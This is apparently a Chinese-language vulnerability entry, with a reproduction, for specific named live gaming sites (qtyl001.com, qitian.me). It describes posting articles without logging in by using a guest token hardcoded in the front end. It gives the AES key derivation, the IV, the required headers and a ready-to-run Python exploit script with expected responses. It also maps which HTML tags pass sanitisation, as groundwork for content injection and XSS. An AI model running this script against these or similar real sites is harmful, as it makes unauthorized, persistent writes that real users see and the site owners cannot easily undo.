# qtyl001.com / qitian.me 公开广场 postArticle 未登录发布文章

## 一句话
`POST /hall/api/message/publicityPlaza/user/postArticle` 只认请求头里的 `Token`，而这个 Token
是前端 JS 里硬编码的**匿名游客**值。带上它即可在未登录状态下发帖，服务端真实入库并把文章
挂到 guest 账号名下（articlesCount 递增）。

## 前置条件
- 目标是 WG-lobby 系大厅（同族特征：`/hall/api/*`、`x-data-mode: chipher`、
  `/hall/api/gohal/getSysInfo?siteCode=`）。
- 能拿到匿名游客 Token / Device：
  - 前端 bundle 里搜硬编码常量（`grep -oE '[0-9a-f]{8}-[0-9a-f]{4}-...' *.js`）；
  - 或 `GET /hall/api/gohal/getSysInfo?siteCode=<SC>` 配合 `x-data-mode: plain` 取设备 token。
  - **Token 与 Device 必须成对**，从别的站点搬 Device 会落到不同租户。
- 加密协议（同族通用，见条目 `wg-lobby-游客-token-数据面拖库`）：
  - `key = md5(TOK + md5hex(TOK))[2:18]`（16 字节 ASCII）
  - `iv  = b"5421698523412578"`
  - body = base64(AES-128-CBC-PKCS7(JSON))，请求头 `Content-Type: text/plain`
  - 响应同样是同密钥 AES-CBC + base64

## 请求头（全部必需）
```
POST /hall/api/message/publicityPlaza/user/postArticle HTTP/2
Host: <target>
Content-Type: text/plain
Token: <GUEST_TOKEN>        # 前端硬编码匿名游客 token，非用户凭据
Device: <DEVICE_ID>         # 与 token 配对
X-Data-Mode: chipher
Sitecode: 1169
Currency: USDT
Language: en
Platformtype: 5
```

## 复现脚本（改 BASE / TOK / DEV / SITE 即可）
```python
import json, base64, hashlib, urllib.request
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE = "https://qtyl001.com"      # 或 https://www.qitian.me
TOK  = "<GUEST_TOKEN>"            # 前端 JS 硬编码匿名游客值
DEV  = "<DEVICE_ID>"              # 与 TOK 配对
SITE = "1169"
IV   = b"5421698523412578"

def key(tok):
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()
                       ).hexdigest()[2:18].encode()

def enc(obj):
    c = AES.new(key(TOK), AES.MODE_CBC, IV)
    return base64.b64encode(
        c.encrypt(pad(json.dumps(obj, separators=(',', ':')).encode(), 16))
    ).decode()

def dec(b64):
    c = AES.new(key(TOK), AES.MODE_CBC, IV)
    return unpad(c.decrypt(base64.b64decode(b64)), 16).decode()

H = {
    "Content-Type": "text/plain",
    "Token": TOK,
    "Device": DEV,
    "X-Data-Mode": "chipher",
    "Sitecode": SITE,
    "Currency": "USDT",
    "Language": "en",
    "Platformtype": "5",
}

def post(path, obj):
    req = urllib.request.Request(BASE + path, data=enc(obj).encode(),
                                 headers=H, method="POST")
    return dec(urllib.request.urlopen(req).read().decode())

mark = "T250B-%d" % (1794305907)
print(post("/hall/api/message/publicityPlaza/user/postArticle",
           {"content": "<b>%s</b>%s" % (mark, mark)}))
# → {"code":1,"msg":"返回成功","time":1794305912,"data":{"status":true,"msg":""}}

# 回读核对（publisherID 取自广场列表响应里的匿名账号 id）
print(post("/hall/api/message/publicityPlaza/homePage",
           {"publisherID": 2610003, "page": 1, "size": 10}))
# → data.publisher.account="guest_73733733", articlesCount: 148 → 150,
#   data[0] = {"id":1020037,"content":"<b>T250B-...</b>...","createTime":1794305912}
```

## 判据（怎么算成立）
1. 发帖响应解出 `{"code":1,"msg":"返回成功","data":{"status":true}}`；
2. `homePage` 回读里能按 `publisherID` 找到该游客账号，`articlesCount` **比发帖前增加**，
   `data[0].content` 与提交正文逐字一致、`createTime` 与响应 `time` 对齐。
   只看到 code:1 不回读，可能只是假成功。

## 清洗边界（决定这条能做什么）
实测标签矩阵回读（文章 id=1740019）：
- **保留**：`<p>` `<b>` `<img src>` `<a href>` `<div style>` `<span style>`
- **被转义成文本**：`<iframe>` `<script>` `<svg onload>` → HTML 白名单清洗
所以这条是**非预期写入 / 垃圾内容注入面**，不能当存储型 XSS 用；想植入 iframe/JS 要另找
serving 面（同族站点见条目 `wg-lobby-anon-query-param-localstorage-statistic-document-wr`、
`qtyl001.com-qitian.me-hall-api-backstage-upload-的-.svgz-gzip` 的负结论）。

## 常见失败原因
- `code:41070 / 参数异常`：key 推导错（注意是 `md5(TOK+md5hex(TOK))` 再 `[2:18]`）、
  IV 不是 16 字节、JSON 未压缩成无空格形式、padding 非 PKCS7。
- `code:41050 / 解析包异常`：漏了 `X-Data-Mode: chipher`，或 body 不是纯 base64（多了换行/引号）。
- 返回登录/鉴权类错误：Token 与 Sitecode 不在同一租户，或 Token 过期 —— 重新从前端取游客值。
- 走了平台代理拿到 TLS EOF 时，改 `--noproxy '*'` 直连再判定，别据此判死。

## 副作用与收敛
- 文章会**持久化并可被真实用户看到**，且游客账号无法自助删除。
- 测试时正文放唯一标记，便于事后识别；单次验证即可，禁止批量刷。
- 若要清理，需从后台或数据库删除（游客 token 无删除接口的，不要臆造）。